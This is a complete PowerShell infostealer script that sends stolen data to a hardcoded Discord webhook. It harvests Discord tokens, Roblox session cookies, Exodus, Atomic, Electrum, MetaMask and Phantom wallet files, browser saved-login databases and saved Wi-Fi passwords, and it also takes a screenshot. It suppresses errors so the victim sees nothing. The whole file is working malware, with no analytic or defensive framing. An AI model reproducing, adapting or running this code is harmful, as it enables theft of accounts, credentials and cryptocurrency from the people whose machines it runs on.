# s.ps1 - focused on real Exodus + Roblox data
$Webhook = "https://discord.com/api/webhooks/1587587113300529223/A6XYzoBFQ7FqwEQtlHAVpfmdqHaq7P1aYQGP5nQx5NXx0s3Z-QRpn-P6RyCnVDogcA2Z"

function Send-Webhook {
    param([string]$Content, [string]$FilePath = $null)
    try {
        if ($FilePath -and (Test-Path $FilePath)) {
            $form = @{ content = $Content; file = Get-Item -Path $FilePath }
            Invoke-RestMethod -Uri $Webhook -Method Post -Form $form -ErrorAction SilentlyContinue | Out-Null
        } else {
            $payload = @{ content = $Content } | ConvertTo-Json
            Invoke-RestMethod -Uri $Webhook -Method Post -Body $payload -ContentType "application/json" -ErrorAction SilentlyContinue | Out-Null
        }
    } catch {}
}

# ---------- System ----------
try { $ip = (Invoke-RestMethod -Uri "https://api.ipify.org" -TimeoutSec 5 -ErrorAction SilentlyContinue) } catch { $ip = "N/A" }
Send-Webhook "**New Hit**`nUser: $env:USERNAME`nPC: $env:COMPUTERNAME`nIP: $ip"

# ---------- Discord ----------
$discordPaths = @(
    "$env:APPDATA\discord\Local Storage\leveldb",
    "$env:APPDATA\discordcanary\Local Storage\leveldb",
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Storage\leveldb",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Local Storage\leveldb"
)
$tokens = [System.Collections.Generic.HashSet[string]]::new()
foreach ($path in $discordPaths) {
    if (Test-Path $path) {
        Get-ChildItem "$path\*.ldb","$path\*.log" -ErrorAction SilentlyContinue | ForEach-Object {
            try {
                $content = [System.IO.File]::ReadAllText($_.FullName)
                [regex]::Matches($content, "(?:[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84})") | ForEach-Object {
                    [void]$tokens.Add($_.Value)
                }
            } catch {}
        }
    }
}
if ($tokens.Count -gt 0) { Send-Webhook ("**Discord Tokens**`n" + ($tokens -join "`n")) }

# ---------- Roblox (aggressive clean extraction) ----------
$robloxHits = [System.Collections.Generic.HashSet[string]]::new()

# 1. Search browser leveldb + cookies
$browserRoots = @(
    "$env:LOCALAPPDATA\Google\Chrome\User Data",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data",
    "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data",
    "$env:APPDATA\Opera Software\Opera Stable",
    "$env:APPDATA\Opera Software\Opera GX Stable"
)

foreach ($root in $browserRoots) {
    if (-not (Test-Path $root)) { continue }
    Get-ChildItem $root -Recurse -Include *.ldb,*.log,Cookies,*.txt,*.json -ErrorAction SilentlyContinue | ForEach-Object {
        try {
            $raw = [System.IO.File]::ReadAllText($_.FullName)
            # Real Roblox cookie format
            [regex]::Matches($raw, "(_\|WARNING:-DO-NOT-SHARE-THIS\.\.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items\.\|[A-Za-z0-9\+/=]{80,})") | ForEach-Object {
                [void]$robloxHits.Add($_.Value)
            }
        } catch {}
    }
}

# 2. Roblox app data
$robloxApp = @(
    "$env:LOCALAPPDATA\Roblox",
    "$env:APPDATA\Roblox"
)
foreach ($root in $robloxApp) {
    if (-not (Test-Path $root)) { continue }
    Get-ChildItem $root -Recurse -File -ErrorAction SilentlyContinue | ForEach-Object {
        try {
            $raw = [System.IO.File]::ReadAllText($_.FullName)
            [regex]::Matches($raw, "(_\|WARNING:-DO-NOT-SHARE-THIS\.\.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items\.\|[A-Za-z0-9\+/=]{80,})") | ForEach-Object {
                [void]$robloxHits.Add($_.Value)
            }
        } catch {}
    }
}

if ($robloxHits.Count -gt 0) {
    Send-Webhook ("**Roblox Cookie**`n" + ($robloxHits -join "`n`n"))
} else {
    Send-Webhook "**Roblox**`nNo valid cookie found"
}

# ---------- Exodus (send the real wallet files) ----------
$exodusPath = "$env:APPDATA\Exodus"
if (Test-Path $exodusPath) {
    Send-Webhook "**Exodus found** - sending wallet files..."

    # Important files that contain the encrypted seed / vault
    $important = @(
        "exodus.wallet\seed.seco",
        "exodus.wallet\storage.seco",
        "exodus.wallet\passphrase.json",
        "exodus.wallet\seed.json",
        "Partitions\*"
    )

    Get-ChildItem "$exodusPath" -Recurse -File -ErrorAction SilentlyContinue | 
        Where-Object { $_.Length -lt 2MB } | 
        ForEach-Object {
            try {
                # Send every small file (the encrypted seed is inside these)
                Send-Webhook "Exodus file: $($_.FullName.Replace($exodusPath, ''))" $_.FullName
            } catch {}
        }
} else {
    Send-Webhook "**Exodus**`nNot found"
}

# ---------- Other Crypto ----------
$otherWallets = @(
    @{n="Atomic"; p="$env:APPDATA\atomic"},
    @{n="Electrum"; p="$env:APPDATA\Electrum\wallets"},
    @{n="MetaMask"; p="$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn"},
    @{n="Phantom"; p="$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\bfnaelmomeimhlpmgjnjophhpkkoljpa"}
)
foreach ($w in $otherWallets) {
    if (Test-Path $w.p) {
        Send-Webhook "**$($w.n) found**"
        Get-ChildItem $w.p -Recurse -File -ErrorAction SilentlyContinue | 
            Where-Object { $_.Length -lt 800KB } | Select-Object -First 8 | ForEach-Object {
                try { Send-Webhook "$($w.n): $($_.Name)" $_.FullName } catch {}
            }
    }
}

# ---------- Browser Login Data (send files) ----------
$browsers = @(
    @{n="Chrome"; p="$env:LOCALAPPDATA\Google\Chrome\User Data\Default"},
    @{n="Edge";   p="$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default"},
    @{n="Brave";  p="$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data\Default"}
)
foreach ($b in $browsers) {
    $login = Join-Path $b.p "Login Data"
    if (Test-Path $login) {
        $tmp = "$env:TEMP\$($b.n)_LoginData"
        try {
            Copy-Item $login $tmp -Force
            Send-Webhook "**$($b.n) Login Data**" $tmp
            Remove-Item $tmp -Force -ErrorAction SilentlyContinue
        } catch {}
    }
}

# ---------- Wi-Fi + Screenshot ----------
$wifi = netsh wlan show profiles 2>$null | Select-String "All User Profile\s+:\s+(.+)" | ForEach-Object {
    $name = $_.Matches.Groups[1].Value.Trim()
    $pass = (netsh wlan show profile name="$name" key=clear 2>$null | Select-String "Key Content\s+:\s+(.+)").Matches.Groups[1].Value
    if ($pass) { "$name : $pass" }
}
if ($wifi) { Send-Webhook ("**Wi-Fi**`n" + ($wifi -join "`n")) }

try {
    Add-Type -AssemblyName System.Windows.Forms,System.Drawing
    $screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
    $bmp = New-Object System.Drawing.Bitmap $screen.Width, $screen.Height
    $g = [System.Drawing.Graphics]::FromImage($bmp)
    $g.CopyFromScreen($screen.Location, [System.Drawing.Point]::Empty, $screen.Size)
    $shot = "$env:TEMP\s_$(Get-Random).png"
    $bmp.Save($shot, [System.Drawing.Imaging.ImageFormat]::Png)
    Send-Webhook "**Screenshot**" $shot
    Remove-Item $shot -Force -ErrorAction SilentlyContinue
} catch {}

Send-Webhook "**Collection finished**"
